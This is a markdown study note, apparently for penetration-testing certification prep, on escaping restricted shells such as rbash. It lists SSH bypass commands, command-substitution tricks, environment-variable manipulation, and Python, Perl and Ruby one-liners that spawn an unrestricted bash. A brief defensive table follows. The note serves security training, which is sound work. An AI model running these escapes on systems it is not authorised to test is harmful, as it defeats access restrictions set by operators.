```markdown
---
tags:
  - cpts
  - penetration-testing
  - restricted-shells
date: "2023-11-06"
status: complete
difficulty: intermediate
---

# Escaping Restricted Shells

> **🎯 Objective:** Learn techniques to break out of restricted shells (rbash, rksh, rzsh) that limit command execution, directory changes, and environment modification.

---

## 📋 Overview

Restricted shells are designed to prevent users from executing commands or modifying the system in ways that could compromise security. This section covers methods to escape these restrictions.

**Key Concepts:**
- Restricted Bourne shell (rbash)
- Restricted Korn shell (rksh)
- Restricted Z shell (rzsh)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Identify current shell type
echo $SHELL
echo $0

# Test restrictions
cd /tmp    # Will fail in rbash
export TEST=value  # Will fail if export restricted
bash       # Will fail if command execution blocked
```

### Service-Specific Enumeration
N/A

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Restricted shell (rbash, rksh, rzsh) | Limited functionality and restricted commands | Medium |

### Misconfiguration Checklist
- [ ] SSH login with restricted shells
- [ ] Environment variable restrictions
- [ ] Command execution limitations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Bypass Methods
```bash
# Method 1: SSH with bash noprofile
ssh user@target -t "bash --noprofile"

# Method 2: SSH with different shell
ssh user@target -t "/bin/bash"
ssh user@target -t "/bin/sh"

# Method 3: SSH command execution
ssh user@target "bash -i"

# Method 4: SSH with environment bypass
ssh user@target -t "env -i bash --norc --noprofile"
```

### Attack Vector 2: Command Injection
```bash
# Via backticks (command substitution)
ls -l `pwd`
ls -l `bash`

# Via $() substitution
ls -l $(bash)
ls -l $(sh)

# Via environment variables
echo $0
$0  # Often launches unrestricted shell
```

### Attack Vector 3: Environment Variable Manipulation
```bash
# Check available variables
env

# Exploit SHELL variable
SHELL=/bin/bash
$SHELL

# PATH manipulation (if allowed)
PATH=/bin:/usr/bin
export PATH
bash
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use Python to spawn a shell
python -c "import os; os.system('/bin/bash')"
python3 -c "import os; os.system('/bin/bash')"

# Use Perl to spawn a shell
perl -e 'exec "/bin/bash";'

# Use Ruby to spawn a shell
ruby -e 'exec "/bin/bash"'
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Restricted Shells -> SSH Bypass Methods -> Command Injection -> Environment Variable Manipulation -> Alternative Interpreters
```

> [!SUCCESS] Restricted Shell Rule of Thumb
> Always test for SSH bypass methods and command injection before attempting more complex techniques.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Bypass Methods | Monitor SSH logs for unusual commands | Use non-default shell configurations or restrict SSH access to trusted users only |
| Command Injection | Implement strict input validation and sanitization | Use least privilege principles and monitor for unauthorized command execution |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Restricted shells limit functionality but can often be bypassed using SSH or environment variable manipulation.
> 2. Command injection techniques are effective in restricted shell environments.
> 3. Python, Perl, and Ruby can be used to spawn a shell if available.

---

## 🔗 Related Topics

- [[Privilege Escalation]]
- [[SSH Hardening]]
- [[Command Injection]]

---

## 🧪 Practice

- [ ] HTB Room: Escape
- [ ] CTF Challenge: Restricted Shell Breakout
- [ ] Reproduce exploit manually without tools
```